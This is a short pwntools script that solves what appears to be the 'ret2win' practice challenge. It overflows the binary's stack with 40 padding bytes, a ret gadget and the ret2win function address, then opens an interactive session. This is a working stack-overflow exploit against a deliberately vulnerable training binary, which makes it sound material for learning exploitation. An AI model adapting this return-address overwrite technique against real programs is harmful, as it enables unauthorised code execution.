from pwn import *
r = process("./ret2win")

payload = b"a"*40
payload += p64(0x40053e) # ret 
payload += p64(0x400756) # ret2win addr


r.sendline(payload)
r.interactive()